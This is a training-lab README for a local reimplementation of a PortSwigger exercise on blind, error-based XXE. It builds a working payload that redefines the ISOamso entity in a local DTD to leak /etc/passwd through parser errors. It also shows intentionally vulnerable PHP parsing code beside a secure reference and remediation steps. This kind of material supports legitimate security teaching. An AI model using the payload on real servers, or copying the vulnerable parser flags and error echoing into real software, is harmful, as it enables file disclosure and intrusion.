# Exploiting XXE to Retrieve Data by Repurposing a Local DTD

## Origin and objective

This lab is a local reimplementation of the PortSwigger Web Security Academy lab [Exploiting XXE to retrieve data by repurposing a local DTD](https://portswigger.net/web-security/xxe/blind/lab-xxe-trigger-error-message-by-repurposing-local-dtd).

The application exposes a Check stock feature that parses XML but does not reflect external entity values in a successful response. The objective is to trigger an XML parser error that contains the contents of /etc/passwd.

This is a blind XXE attack through an error message:

- XXE (XML External Entity) occurs when an XML parser resolves an entity that references an external resource.
- Blind XXE means the parser may process the entity, but the application does not return its value in the normal response.
- Error-based XXE uses a parser error as an output channel for sensitive data.
- Local DTD repurposing loads a DTD already present on the server and redefines one of its entities to carry the exploit chain.

Relevant files:

- [Vulnerable source: app/check-stock.php](app/check-stock.php)
- [Final payload: tests/repurpose-local-dtd.xml](tests/repurpose-local-dtd.xml)
- [Local DTD: dtd/docbookx.dtd](dtd/docbookx.dtd)
- [Safe reference implementation: secure-reference/check-stock.php](secure-reference/check-stock.php)

## Start the lab with Docker

From PowerShell:

~~~powershell
docker compose up --build -d
~~~

Open [http://localhost:8004](http://localhost:8004), open a product, and click Check stock. Use Burp Proxy to intercept POST /check-stock.php and send it to Repeater.

Stop the lab with:

~~~powershell
docker compose down
~~~

## Normal request baseline

The browser sends:

~~~xml
<stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>
~~~

The endpoint returns In stock. Establishing this baseline is important because it provides a known-good response for comparison with every later payload.

## Root cause in the vulnerable code

The vulnerable source is [app/check-stock.php](app/check-stock.php). The following parser configuration is the first root cause:

~~~php
// VULNERABLE: these flags load external DTDs and expand attacker-controlled entities.
$xml = simplexml_load_string(
    $input,
    'SimpleXMLElement',
    LIBXML_NOENT | LIBXML_DTDLOAD | LIBXML_DTDATTR
);
~~~

```LIBXML_DTDLOAD``` allows external DTD loading. LIBXML_NOENT enables entity substitution. Together, these options allow attacker-controlled XML to request external resources such as ```file:///etc/passwd```. ```LIBXML_DTDATTR``` is not the primary cause, but DTD processing is unnecessary for this endpoint and increases the attack surface.

The second root cause is verbose parser error handling:

~~~php
// VULNERABLE: parser diagnostics can contain attacker-influenced local-file data.
foreach ($errors as $error) {
    $message = trim($error->message);
    if ($message !== '') echo $message . "\n";
}
~~~

When the parser attempts to open ```file:///nonexistent/<data>```, the diagnostic contains the attempted URI. If <data> is the contents of ```/etc/passwd```, echoing the diagnostic turns the HTTP response into a data-exfiltration channel.

```LIBXML_NONET``` alone would not fix this issue. It blocks network access, but does not necessarily block local ```file:// access```. The parser must not load or expand attacker-controlled DTDs/entities, and parser diagnostics must not be returned to the client.

## Reproduce the vulnerability step by step

This section follows a realistic investigation. It starts without assuming that the endpoint is vulnerable, uses a small payload at each stage, and records what each result proves.

### Step 1 — Establish a baseline

Send the normal XML body shown above.

Result: In stock.

This confirms that the endpoint accepts an XML document and gives us a known-good response. At this point, there is no evidence of XXE; only an XML parsing surface has been identified.

### Step 2 — Test whether DOCTYPE and internal entities are accepted

Submit a harmless internal entity:

~~~xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE stockCheck [
  <!ENTITY marker "XXE_TEST">
]>
<stockCheck><productId>&marker;</productId><storeId>1</storeId></stockCheck>
~~~

![Step 2 - internal entity marker](evidence/step-2-marker.png)

The evidence shows an Invalid product ID response. The request was accepted far enough to reach application-level validation; the endpoint did not simply reject the presence of DOCTYPE. The value of productId is not reflected in the response.

Entity expansion means that the parser resolves the entity reference &amp;marker; to XXE_TEST before the application consumes the XML. If the entity references a file or URL, the same mechanism can cause local file access or server-side request forgery (SSRF).

Conclusion: the client controls the XML DTD/entity declarations, but the response does not yet provide a useful data output channel.

### Step 3 — Attempt a direct XXE file read

Try the standard reflected XXE technique:

~~~xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE stockCheck [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<stockCheck><productId>&xxe;</productId><storeId>1</storeId></stockCheck>
~~~

![Step 3 - direct XXE file read](evidence/step-3-direct-xxe.png)

The evidence shows another Invalid product ID response and does not display ```/etc/passwd```. This is consistent with blind XXE: the parser may have resolved the entity, but the application does not reflect the entity value.

| Observation | Interpretation |
| --- | --- |
| The response contains root:x:... | A reflected XXE file read may be working. |
| The response remains application-level validation output | The endpoint may be blind and needs another output channel. |
| The response contains a parser error | Entity resolution, URI access, or XML syntax may be restricted. |

Conclusion: direct output is not available, so the next goal is to make the parser place the file contents inside an error message.

### Step 4 — Confirm that a local external DTD can be loaded

The original PortSwigger lab suggests ```/usr/share/yelp/dtd/docbookx.dtd``` as a common DTD path on GNOME systems. This local Docker lab provides a training DTD at the same path.

First, load the DTD without adding the exploit chain:

~~~xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE stockCheck [
  <!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
  %local_dtd;
]>
<stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>
~~~

![Step 4 - local DTD](evidence/step-4-local-dtd.png)

The evidence shows an HTTP 200 response whose body is 406 from the PortSwigger endpoint. The changed application result demonstrates that this request reached the external-DTD processing path of the original lab.

```local_dtd``` is a parameter entity. The percent sign means that it is referenced inside the DTD rather than as normal XML content. SYSTEM file:// instructs the parser to read a resource from the server filesystem. The reference %local_dtd; then expands and processes that external DTD.

The local DTD contains:

~~~dtd
<!ENTITY % ISOamso "&#x2212;">
%ISOamso;
~~~

Conclusion: an existing parameter entity named ISOamso has been identified. This is the entity that the final payload will redefine.

### Step 5 — Test an error-based chain and understand the limitation

The error-based idea is to read /etc/passwd, place its contents into the name of a nonexistent file, and obtain the data from the resulting error:

~~~xml
<!DOCTYPE stockCheck [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % eval "<!ENTITY % error SYSTEM 'file:///nonexistent/%file;'>">
  %eval;
  %error;
]>
~~~

![Step 5 - nested parameter entity error](evidence/step-5-nested-error.png)

The evidence shows the parser error: The entity '%' must immediately follow the '%' in the parameter entity reference. The parser rejected this nested parameter-entity construction when it was placed directly in the internal subset.

This failed attempt is informative. XML parser rules restrict the use of one parameter entity inside the declaration of another when the entire chain is defined in the internal subset. Therefore, the error chain cannot simply be pasted into the internal DTD and expected to work.

Conclusion: an external DTD context is required. The solution is to redefine an entity that already exists in the external DTD, then load that DTD.

### Step 6 — Redefine ISOamso and complete the exploit

Use the final payload:

~~~xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE stockCheck [
  <!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
  <!ENTITY % ISOamso '
    <!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
    <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
    &#x25;eval;
    &#x25;error;
  '>
  %local_dtd;
]>
<stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>
~~~

![Step 6 - passwd disclosed in parser error](evidence/step-6-passwd.png)

The evidence shows HTTP 400 and an error URI containing root:x:0:0:root:/root:/bin/bash, followed by other /etc/passwd entries.

Why this works:

1. The payload declares  ```local_dtd```, pointing to the existing DTD on the server.
2. It redefines ISOamso before local_dtd is expanded. The malicious value replaces the original harmless value when the external DTD is processed.
3. The nested ```%file``` entity reads ```file:///etc/passwd```.
4. ```%eval``` dynamically creates an %error entity whose system identifier contains %file;.
5. ```%error;``` makes the parser request ```file:///nonexistent/<contents of /etc/passwd>```.
6. The file does not exist, so libxml creates a diagnostic containing the attempted URI and the file contents.
7. The vulnerable application echoes the diagnostic in the HTTP 400 response.

The character references have a parser-specific purpose:

- &#x25; decodes to %. It creates a parameter-entity declaration/reference after the outer value is expanded.
- &#x26;#x25; creates the text &#x25;, which becomes % in the dynamically generated declaration.
- &#x27; decodes to a single quote and prevents the nested SYSTEM value from terminating the surrounding string too early.

These references are not merely obfuscation. They preserve valid DTD syntax across the nested parsing stages.

## Detailed attack data flow

~~~text
[1] Attacker / Burp Repeater
    Sends XML containing DOCTYPE, local_dtd, and the ISOamso redefinition
          |
          v
[2] Apache and PHP endpoint
    Reads the request body from php://input
          |
          v
[3] SimpleXML delegates to libxml
    LIBXML_DTDLOAD -> loads external DTDs
    LIBXML_NOENT   -> expands entity values
          |
          v
[4] Local DTD resolution
    Reads /usr/share/yelp/dtd/docbookx.dtd
    Uses the attacker-controlled ISOamso definition
          |
          v
[5] Nested entity expansion
    %file  -> reads file:///etc/passwd
    %eval  -> declares %error dynamically
    %error -> requests file:///nonexistent/<passwd-data>
          |
          v
[6] File lookup failure
    libxml builds a diagnostic containing the URI and passwd-data
          |
          v
[7] Vulnerable response handling
    libxml_get_errors() is iterated
    $error->message is echoed to the client
          |
          v
[8] Burp Repeater
    Receives HTTP 400 containing /etc/passwd
~~~

The exploit requires all three conditions:

~~~text
Attacker controls XML and DOCTYPE
        +
Parser loads external DTDs and expands entities
        +
Application returns verbose parser diagnostics
        =
Blind XXE -> local file disclosure through an error message
~~~

Removing any one of these conditions breaks this exploit chain.

## Vulnerable code versus safe code

The intentionally vulnerable implementation is [app/check-stock.php](app/check-stock.php). The source comments mark the vulnerable lines in English:

~~~php
// VULNERABLE: these flags load external DTDs and expand attacker-controlled entities.
$xml = simplexml_load_string(
    $input,
    'SimpleXMLElement',
    LIBXML_NOENT | LIBXML_DTDLOAD | LIBXML_DTDATTR
);

// VULNERABLE: parser diagnostics can contain attacker-influenced local-file data.
foreach ($errors as $error) {
    $message = trim($error->message);
    if ($message !== '') echo $message . "\n";
}
~~~

The complete safe reference is [secure-reference/check-stock.php](secure-reference/check-stock.php). It is not copied into the webroot because the training lab must remain exploitable.

| Security concern | Vulnerable implementation | Safe implementation |
| --- | --- | --- |
| External DTDs | ```LIBXML_DTDLOAD``` is enabled | DTD loading is not enabled |
| Entity expansion | ```LIBXML_NOENT``` is enabled | substituteEntities is false |
| External resources | resolveExternals is not disabled | resolveExternals is false |
| DOCTYPE | Accepted without an explicit policy | Rejected before and after parsing |
| Parser errors | Raw libxml messages are echoed | A generic client message is returned |
| Input validation | IDs are not strictly validated | IDs must contain digits only |

Safe parser configuration:

~~~php
$input = file_get_contents('php://input');
if ($input === '' || preg_match('/<!DOCTYPE\\b/i', $input) === 1) {
    http_response_code(400);
    exit('Invalid stock request.');
}

$document = new DOMDocument();
$document->resolveExternals = false;
$document->substituteEntities = false;

// SAFE: do not enable NOENT, DTDLOAD, or DTDATTR for untrusted XML.
$parsed = $document->loadXML($input, LIBXML_NONET | LIBXML_NOERROR | LIBXML_NOWARNING);
if (!$parsed || $document->doctype !== null) {
    http_response_code(400);
    exit('Invalid stock request.');
}
~~~

The safe version rejects DOCTYPE before parsing, does not load or substitute external entities, does not expose parser diagnostics, and validates the expected values. ```LIBXML_NONET``` is defense in depth for network access; it is not a replacement for blocking DTD/entity processing because it does not reliably prevent local file:// access.

## Remediation guidance

1. Prefer JSON or form data when the endpoint only needs productId and storeId.
2. Reject DOCTYPE before parsing untrusted XML.
3. Do not enable ```LIBXML_NOENT, LIBXML_DTDLOAD, or LIBXML_DTDATTR``` for client-controlled XML.
4. Set resolveExternals and substituteEntities to false.
5. Return a generic error to the client and log parser details server-side only.
6. Validate the root element and both identifiers.
7. Run the service with least privilege and avoid storing unnecessary secrets in the container filesystem.

## Conclusion

The investigation does not begin with the final payload. It progresses from a baseline, to DOCTYPE/entity acceptance, to a direct file-read attempt, to blind-response analysis, to local DTD discovery, and finally to the ISOamso redefinition that enables error-based exfiltration.

When the attacker controls the XML, the parser loads and expands external entities, and the application returns verbose parser errors, blind XXE can become local file disclosure.
